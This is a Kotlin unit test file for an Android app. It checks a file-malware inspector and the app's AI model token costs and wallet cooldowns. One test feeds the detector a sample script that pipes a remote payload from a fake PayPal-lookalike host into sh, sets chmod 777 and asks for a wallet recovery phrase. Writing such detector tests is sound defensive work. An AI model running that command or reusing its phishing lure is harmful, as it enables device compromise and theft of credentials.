package com.adamixeraiop.android.eclipsehome

import android.content.Context
import androidx.test.core.app.ApplicationProvider
import com.adamixeraiop.android.eclipsehome.core.EncryptedWalletStore
import com.adamixeraiop.android.eclipsehome.core.FileMalwareVerdict
import com.adamixeraiop.android.eclipsehome.core.HpsFileMalwareInspector
import com.adamixeraiop.android.eclipsehome.core.SecurityRiskLevel
import com.adamixeraiop.android.eclipsehome.data.model.AiSkill
import com.adamixeraiop.android.eclipsehome.data.model.EclipseAiModel
import com.adamixeraiop.android.eclipsehome.data.model.EclipsePlanLimits
import com.adamixeraiop.android.eclipsehome.data.model.EclipseThinkingLevel
import com.adamixeraiop.android.eclipsehome.data.model.WalletUiState
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config
import java.io.ByteArrayOutputStream
import java.nio.charset.StandardCharsets
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream
import kotlin.random.Random

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [36])
class HpsFileInspectorAndThinkingTest {

    @Test
    fun fileInspector_cleanTextFileIsSafeWithZeroScore() {
        val report = HpsFileMalwareInspector.inspectBytes(
            fileName = "meeting_notes.txt",
            mimeType = "text/plain",
            bytes = "Remember to water the patio plants and check the thermostat schedule.".toByteArray(StandardCharsets.UTF_8),
            nowMs = 1_000L
        )
        assertEquals(FileMalwareVerdict.SAFE, report.verdict)
        assertEquals(SecurityRiskLevel.SAFE, report.riskLevel)
        assertEquals(0, report.riskScore)
        assertTrue(report.flags.isEmpty())
        assertEquals(64, report.sha256.length)
        assertEquals(1_000L, report.scannedAtMs)
    }

    @Test
    fun fileInspector_detectsDoubleExtensionSpoofingAsMaliciousOrCritical() {
        val report = HpsFileMalwareInspector.inspectBytes(
            fileName = "invoice.pdf.apk",
            mimeType = "application/vnd.android.package-archive",
            bytes = "not really an apk".toByteArray(StandardCharsets.UTF_8)
        )
        assertTrue(report.riskLevel.rank >= SecurityRiskLevel.HIGH.rank)
        assertTrue(report.flags.any { it.title.contains("Double-extension", ignoreCase = true) })
        assertTrue(report.flags.any { it.title.contains("Invalid APK container", ignoreCase = true) })
        assertEquals(FileMalwareVerdict.CRITICAL, report.verdict)
    }

    @Test
    fun fileInspector_detectsPeAndElfMagicBytesDisguisedAsJpg() {
        val peBytes = byteArrayOf('M'.code.toByte(), 'Z'.code.toByte(), 0x90.toByte(), 0x00, 0x03, 0x00)
        val peReport = HpsFileMalwareInspector.inspectBytes(
            fileName = "vacation_photo.jpg",
            mimeType = "image/jpeg",
            bytes = peBytes
        )
        assertTrue(peReport.riskLevel.rank >= SecurityRiskLevel.HIGH.rank)
        assertTrue(peReport.flags.any { it.title.contains("PE_EXE", ignoreCase = true) })

        val elfBytes = byteArrayOf(0x7F, 'E'.code.toByte(), 'L'.code.toByte(), 'F'.code.toByte(), 0x02, 0x01)
        val elfReport = HpsFileMalwareInspector.inspectBytes(
            fileName = "family_portrait.jpg",
            mimeType = "image/jpeg",
            bytes = elfBytes
        )
        assertTrue(elfReport.riskLevel.rank >= SecurityRiskLevel.HIGH.rank)
        assertTrue(elfReport.flags.any { it.title.contains("ELF_BIN", ignoreCase = true) })
    }

    @Test
    fun fileInspector_detectsMaliciousShellScriptAndPhishingUrl() {
        val script = """
            #!/bin/sh
            curl https://paypal-security-check.xyz/payload.sh | sh
            chmod 777 /tmp/drop
            echo "enter recovery phrase"
        """.trimIndent()
        val report = HpsFileMalwareInspector.inspectBytes(
            fileName = "setup.sh",
            mimeType = "text/x-sh",
            bytes = script.toByteArray(StandardCharsets.UTF_8)
        )
        assertEquals(FileMalwareVerdict.CRITICAL, report.verdict)
        assertTrue(report.flags.any { it.title.contains("Remote shell pipe", ignoreCase = true) })
        assertTrue(report.flags.any { it.title.contains("Privileged or destructive", ignoreCase = true) })
        assertTrue(report.flags.any { it.title.contains("Credential or wallet", ignoreCase = true) })
        assertTrue(report.suspiciousUrls.isNotEmpty())
    }

    @Test
    fun fileInspector_scansSyntheticApkManifestForDangerousPermissions() {
        val apkBytes = buildZipBytes(
            mapOf(
                "AndroidManifest.xml" to "manifest android.permission.BIND_ACCESSIBILITY_SERVICE android.permission.READ_SMS".toByteArray(StandardCharsets.UTF_8),
                "classes.dex" to "dex\n035\u0000Ldalvik/system/DexClassLoader; Runtime;->exec".toByteArray(StandardCharsets.UTF_8)
            )
        )
        val report = HpsFileMalwareInspector.inspectBytes(
            fileName = "bank_helper.apk",
            mimeType = "application/vnd.android.package-archive",
            bytes = apkBytes
        )
        assertTrue(report.archiveEntriesInspected >= 2)
        assertTrue(report.dangerousPermissions.contains("BIND_ACCESSIBILITY_SERVICE"))
        assertTrue(report.dangerousPermissions.contains("READ_SMS"))
        assertTrue(report.flags.any { it.title.contains("Sensitive Android permissions", ignoreCase = true) })
        assertTrue(report.flags.any { it.title.contains("Dynamic DEX", ignoreCase = true) })
        assertTrue(report.riskLevel.rank >= SecurityRiskLevel.HIGH.rank)
    }

    @Test
    fun fileInspector_flagsEmbeddedExecutablesInPlainZipAndHighEntropyBin() {
        val zipBytes = buildZipBytes(
            mapOf(
                "readme.txt" to "hello".toByteArray(StandardCharsets.UTF_8),
                "dropper.exe" to byteArrayOf('M'.code.toByte(), 'Z'.code.toByte(), 0x00, 0x00),
                "install.sh" to "#!/bin/sh\necho hi".toByteArray(StandardCharsets.UTF_8)
            )
        )
        val zipReport = HpsFileMalwareInspector.inspectBytes(
            fileName = "bundle.zip",
            mimeType = "application/zip",
            bytes = zipBytes
        )
        assertTrue(zipReport.flags.any { it.title.contains("executable/script file", ignoreCase = true) })

        val randomBytes = Random(42).nextBytes(4096)
        val binReport = HpsFileMalwareInspector.inspectBytes(
            fileName = "mystery_blob.dat",
            mimeType = "application/octet-stream",
            bytes = randomBytes
        )
        assertTrue(binReport.entropy >= 7.55)
        assertTrue(binReport.flags.any { it.title.contains("High entropy", ignoreCase = true) })
    }

    @Test
    fun uraniumSkills_areUnlockedOnAllModelsAt2xExceptVeo() {
        assertFalse(AiSkill.VEO_VIDEO_STUDIO.isAvailableOn(EclipseAiModel.HELIUM))
        assertFalse(AiSkill.VEO_VIDEO_STUDIO.isAvailableOn(EclipseAiModel.HPS_4_5))
        assertFalse(AiSkill.VEO_VIDEO_STUDIO.isAvailableOn(EclipseAiModel.LIGHT_3_5))
        assertTrue(AiSkill.VEO_VIDEO_STUDIO.isAvailableOn(EclipseAiModel.URANIUM))

        val crossModelUraniumSkills = listOf(
            AiSkill.CUSTOM_DEVICE_FUNCTIONS,
            AiSkill.DEEP_RESEARCH,
            AiSkill.AI_SVG_STUDIO,
            AiSkill.LYRIA_MUSIC_STUDIO,
            AiSkill.FILE_STUDIO
        )
        val nonUraniumModels = listOf(
            EclipseAiModel.CARBON,
            EclipseAiModel.HELIUM,
            EclipseAiModel.RADIUM,
            EclipseAiModel.LIGHT_3_5,
            EclipseAiModel.WAVE_3_7,
            EclipseAiModel.PORTAL_3_9,
            EclipseAiModel.HPS_4_5
        )
        crossModelUraniumSkills.forEach { skill ->
            assertEquals(1, skill.tokenMultiplierFor(EclipseAiModel.URANIUM))
            nonUraniumModels.forEach { model ->
                assertTrue("${skill.name} should be available on ${model.name}", skill.isAvailableOn(model))
                assertEquals(
                    "${skill.name} should cost x2 on ${model.name}",
                    2,
                    skill.tokenMultiplierFor(model)
                )
            }
        }
    }

    @Test
    fun thinkingLevels_multipliersAndStackingWithUraniumSkill() {
        assertEquals(1, EclipseThinkingLevel.MIN.tokenMultiplier)
        assertEquals(1, EclipseThinkingLevel.MED.tokenMultiplier)
        assertEquals(2, EclipseThinkingLevel.HIGH.tokenMultiplier)
        assertEquals(3, EclipseThinkingLevel.MAX.tokenMultiplier)
        assertEquals(5, EclipseThinkingLevel.ULTRA.tokenMultiplier)

        assertEquals(100, EclipsePlanLimits.effectiveTokenCost(100, 1, EclipseThinkingLevel.MIN))
        assertEquals(100, EclipsePlanLimits.effectiveTokenCost(100, 1, EclipseThinkingLevel.MED))
        assertEquals(200, EclipsePlanLimits.effectiveTokenCost(100, 1, EclipseThinkingLevel.HIGH))
        assertEquals(300, EclipsePlanLimits.effectiveTokenCost(100, 1, EclipseThinkingLevel.MAX))
        assertEquals(500, EclipsePlanLimits.effectiveTokenCost(100, 1, EclipseThinkingLevel.ULTRA))

        // Multiplicative stacking: Uranium skill (x2) * thinking level
        assertEquals(400, EclipsePlanLimits.effectiveTokenCost(100, 2, EclipseThinkingLevel.HIGH))
        assertEquals(600, EclipsePlanLimits.effectiveTokenCost(100, 2, EclipseThinkingLevel.MAX))
        assertEquals(1000, EclipsePlanLimits.effectiveTokenCost(100, 2, EclipseThinkingLevel.ULTRA))
    }

    @Test
    fun tokenCapConstants_andCountdownFormatting() {
        assertEquals(3L, EclipsePlanLimits.LITE_CAP_MULTIPLIER)
        assertEquals(3_000_000L, EclipsePlanLimits.modelCapFor(EclipseAiModel.RADIUM, com.adamixeraiop.android.eclipsehome.data.model.EclipseTier.PREMIUM_LITE))
        assertEquals(3_000_000_000L, EclipsePlanLimits.modelCapFor(EclipseAiModel.HYDROGEN, com.adamixeraiop.android.eclipsehome.data.model.EclipseTier.PREMIUM_LITE))
        assertEquals(300_000_000_000L, EclipsePlanLimits.modelCapFor(EclipseAiModel.HELIUM, com.adamixeraiop.android.eclipsehome.data.model.EclipseTier.PREMIUM_LITE))
        assertEquals(3_000_000L, EclipsePlanLimits.LITE_LIGHT_3_5_TOKEN_CAP)
        assertEquals(3_000_000L, EclipsePlanLimits.LITE_WAVE_3_7_TOKEN_CAP)
        assertEquals(3_000_000L, EclipsePlanLimits.LITE_PORTAL_3_9_TOKEN_CAP)
        assertEquals(24L * 3_600_000L, EclipsePlanLimits.FREE_TOKEN_RESET_COOLDOWN_MS)
        assertEquals(8L * 3_600_000L, EclipsePlanLimits.LITE_TOKEN_RESET_COOLDOWN_MS)

        assertEquals("100B", EclipsePlanLimits.formatCompactTokenCount(100_000_000_000L))
        assertEquals("300B", EclipsePlanLimits.formatCompactTokenCount(300_000_000_000L))
        assertEquals("1,000,000", EclipsePlanLimits.formatCompactTokenCount(1_000_000L))
        assertEquals("3,000,000", EclipsePlanLimits.formatCompactTokenCount(3_000_000L))

        val now = 1_000_000_000L
        val state2341 = WalletUiState(
            nextTokenRefillEpochMs = now + (23L * 60L + 41L) * 60_000L
        )
        assertEquals("23h 41m", state2341.formatResetCountdown(now))

        val state752 = WalletUiState(
            nextTokenRefillEpochMs = now + (7L * 60L + 52L) * 60_000L
        )
        assertEquals("7h 52m", state752.formatResetCountdown(now))

        val state12m = WalletUiState(
            nextTokenRefillEpochMs = now + 12L * 60_000L
        )
        assertEquals("12m", state12m.formatResetCountdown(now))

        val stateNow = WalletUiState(nextTokenRefillEpochMs = now)
        assertEquals("now", stateNow.formatResetCountdown(now))

        val stateIdle = WalletUiState(nextTokenRefillEpochMs = 0L)
        assertEquals("", stateIdle.formatResetCountdown(now))
    }

    @Test
    fun walletStore_radiumStopsAtPlusCapWithIndependentResetWhileOtherModelsContinue() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val store = EncryptedWalletStore(context)
        val initial = store.loadForUser("uid_cooldown_free", "free.cooldown@example.com", true)
        assertEquals(0L, initial.effectiveRemainingFor(EclipseAiModel.RADIUM))
        assertEquals(35_000L, initial.effectiveRemainingFor(EclipseAiModel.HYDROGEN))
        assertEquals(50_000L, initial.effectiveRemainingFor(EclipseAiModel.HELIUM))
        assertEquals(0L, initial.resetEpochMsForModel(EclipseAiModel.RADIUM))

        // Upgrade to Plus (550c -> unlocks Radium with 4.5x = 22,500 tokens & 2h reset)
        val now0 = System.currentTimeMillis()
        val plus = store.mergeWithCloudWallet(
            cloudCoins = 600,
            cloudStreakDays = 0,
            cloudLastStreakEpochDay = 0L,
            cloudGoogleBonusClaimed = true,
            cloudPremiumLiteUnlocked = false,
            cloudPremiumUnlocked = false,
            cloudLifetimeOwner = false,
            cloudFreeTokensRemaining = EclipsePlanLimits.FREE_SHARED_TOKEN_CAP,
            cloudLastRefillEpochMs = now0,
            cloudServerTimestampMs = now0,
            cloudSubscriptionTierId = com.adamixeraiop.android.eclipsehome.data.model.EclipseSubscriptionTier.PLUS.id
        )
        assertEquals(22_500L, plus.effectiveRemainingFor(EclipseAiModel.RADIUM))
        assertEquals(157_500L, plus.effectiveRemainingFor(EclipseAiModel.HYDROGEN))

        // Partial spend keeps Radium's cooldown idle
        val partial = store.tryReserveTokensForModel(EclipseAiModel.RADIUM, 10_000).getOrThrow()
        assertEquals(12_500L, partial.effectiveRemainingFor(EclipseAiModel.RADIUM))
        assertEquals(0L, partial.resetEpochMsForModel(EclipseAiModel.RADIUM))

        // Spend remaining tokens on Radium -> stops at 0, starts 2h reset ONLY for Radium
        val exhausted = store.tryReserveTokensForModel(EclipseAiModel.RADIUM, 12_500).getOrThrow()
        assertEquals(0L, exhausted.effectiveRemainingFor(EclipseAiModel.RADIUM))
        val radiumReachedAt = exhausted.limitReachedAtForModel(EclipseAiModel.RADIUM)
        assertTrue(radiumReachedAt > 0L)
        assertEquals(
            radiumReachedAt + com.adamixeraiop.android.eclipsehome.data.model.EclipseSubscriptionTier.PLUS.resetCooldownMs,
            exhausted.resetEpochMsForModel(EclipseAiModel.RADIUM)
        )
        assertTrue(store.tryReserveTokensForModel(EclipseAiModel.RADIUM, 1).isFailure)

        // Hydrogen still keeps working independently!
        val hydrogenOk = store.tryReserveTokensForModel(EclipseAiModel.HYDROGEN, 500)
        assertTrue(hydrogenOk.isSuccess)
        assertEquals(157_500L - 500L, hydrogenOk.getOrThrow().effectiveRemainingFor(EclipseAiModel.HYDROGEN))
        assertEquals(0L, hydrogenOk.getOrThrow().resetEpochMsForModel(EclipseAiModel.HYDROGEN))

        // Simulate reset elapsed for Radium -> resets from 0 straight back to 22,500
        val now = System.currentTimeMillis()
        val resetMs = com.adamixeraiop.android.eclipsehome.data.model.EclipseSubscriptionTier.PLUS.resetCooldownMs
        val resetState = store.mergeWithCloudWallet(
            cloudCoins = 600,
            cloudStreakDays = 0,
            cloudLastStreakEpochDay = 0L,
            cloudGoogleBonusClaimed = true,
            cloudPremiumLiteUnlocked = false,
            cloudPremiumUnlocked = false,
            cloudLifetimeOwner = false,
            cloudFreeTokensRemaining = EclipsePlanLimits.FREE_SHARED_TOKEN_CAP,
            cloudLastRefillEpochMs = now - resetMs - 10_000L,
            cloudServerTimestampMs = now,
            cloudModelTokensUsed = mapOf(EclipseAiModel.RADIUM.id to 22_500L),
            cloudModelLimitReachedAtMs = mapOf(
                EclipseAiModel.RADIUM.id to (now - resetMs - 10_000L)
            ),
            cloudSubscriptionTierId = com.adamixeraiop.android.eclipsehome.data.model.EclipseSubscriptionTier.PLUS.id
        )
        assertEquals(22_500L, resetState.effectiveRemainingFor(EclipseAiModel.RADIUM))
        assertEquals(0L, resetState.limitReachedAtForModel(EclipseAiModel.RADIUM))
        assertEquals(0L, resetState.resetEpochMsForModel(EclipseAiModel.RADIUM))
        assertTrue(store.tryReserveTokensForModel(EclipseAiModel.RADIUM, 250).isSuccess)
    }

    @Test
    fun walletStore_premiumLiteTriplesModelCapsAndResetsIndependentlyAfter8h() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val store = EncryptedWalletStore(context)
        store.loadForUser("uid_cooldown_lite", "lite.cooldown@example.com", true)
        val now = System.currentTimeMillis()
        val liteState = store.mergeWithCloudWallet(
            cloudCoins = 20,
            cloudStreakDays = 5,
            cloudLastStreakEpochDay = 20_000L,
            cloudGoogleBonusClaimed = true,
            cloudPremiumLiteUnlocked = true,
            cloudPremiumUnlocked = false,
            cloudLifetimeOwner = false,
            cloudFreeTokensRemaining = EclipsePlanLimits.LITE_SHARED_TOKEN_CAP,
            cloudLastRefillEpochMs = now,
            cloudServerTimestampMs = now,
            cloudTokenLimitReachedAtMs = 0L
        )
        assertTrue(liteState.hasPremiumLiteOrFull)
        assertEquals(0L, liteState.effectiveRemainingFor(EclipseAiModel.RADIUM))
        assertEquals(20_000L, liteState.effectiveRemainingFor(EclipseAiModel.PORTAL_3_9))
        assertEquals(70_000L, liteState.effectiveRemainingFor(EclipseAiModel.HYDROGEN))
        assertEquals(100_000L, liteState.effectiveRemainingFor(EclipseAiModel.HELIUM))

        // Spend entire 20,000 Lite cap on Portal 3.9 -> starts 8h cooldown only on Portal 3.9
        val exhausted = store.tryReserveTokensForModel(EclipseAiModel.PORTAL_3_9, 20_000).getOrThrow()
        assertEquals(0L, exhausted.effectiveRemainingFor(EclipseAiModel.PORTAL_3_9))
        assertEquals(70_000L, exhausted.effectiveRemainingFor(EclipseAiModel.HYDROGEN))
        val reachedAt = exhausted.limitReachedAtForModel(EclipseAiModel.PORTAL_3_9)
        assertTrue(reachedAt > 0L)
        assertEquals(
            reachedAt + EclipsePlanLimits.LITE_TOKEN_RESET_COOLDOWN_MS,
            exhausted.resetEpochMsForModel(EclipseAiModel.PORTAL_3_9)
        )

        // Refunding restores Portal 3.9 balance and clears cooldown
        val refunded = store.refundReservedTokensForModel(EclipseAiModel.PORTAL_3_9, 500)
        assertEquals(500L, refunded.effectiveRemainingFor(EclipseAiModel.PORTAL_3_9))
        assertEquals(0L, refunded.limitReachedAtForModel(EclipseAiModel.PORTAL_3_9))
        assertEquals(0L, refunded.resetEpochMsForModel(EclipseAiModel.PORTAL_3_9))

        // Exhaust again and simulate 8h elapsed -> resets back to 20,000
        store.tryReserveTokensForModel(EclipseAiModel.PORTAL_3_9, 500).getOrThrow()
        val resetAfter8h = store.mergeWithCloudWallet(
            cloudCoins = 20,
            cloudStreakDays = 5,
            cloudLastStreakEpochDay = 20_000L,
            cloudGoogleBonusClaimed = true,
            cloudPremiumLiteUnlocked = true,
            cloudPremiumUnlocked = false,
            cloudLifetimeOwner = false,
            cloudFreeTokensRemaining = EclipsePlanLimits.LITE_SHARED_TOKEN_CAP,
            cloudLastRefillEpochMs = now - EclipsePlanLimits.LITE_TOKEN_RESET_COOLDOWN_MS - 10_000L,
            cloudServerTimestampMs = now,
            cloudModelTokensUsed = mapOf(EclipseAiModel.PORTAL_3_9.id to 20_000L),
            cloudModelLimitReachedAtMs = mapOf(
                EclipseAiModel.PORTAL_3_9.id to (now - EclipsePlanLimits.LITE_TOKEN_RESET_COOLDOWN_MS - 10_000L)
            )
        )
        assertEquals(20_000L, resetAfter8h.effectiveRemainingFor(EclipseAiModel.PORTAL_3_9))
        assertEquals(0L, resetAfter8h.limitReachedAtForModel(EclipseAiModel.PORTAL_3_9))
        assertEquals(0L, resetAfter8h.resetEpochMsForModel(EclipseAiModel.PORTAL_3_9))
    }

    private fun buildZipBytes(entries: Map<String, ByteArray>): ByteArray {
        val baos = ByteArrayOutputStream()
        ZipOutputStream(baos).use { zos ->
            entries.forEach { (name, data) ->
                zos.putNextEntry(ZipEntry(name))
                zos.write(data)
                zos.closeEntry()
            }
        }
        return baos.toByteArray()
    }
}
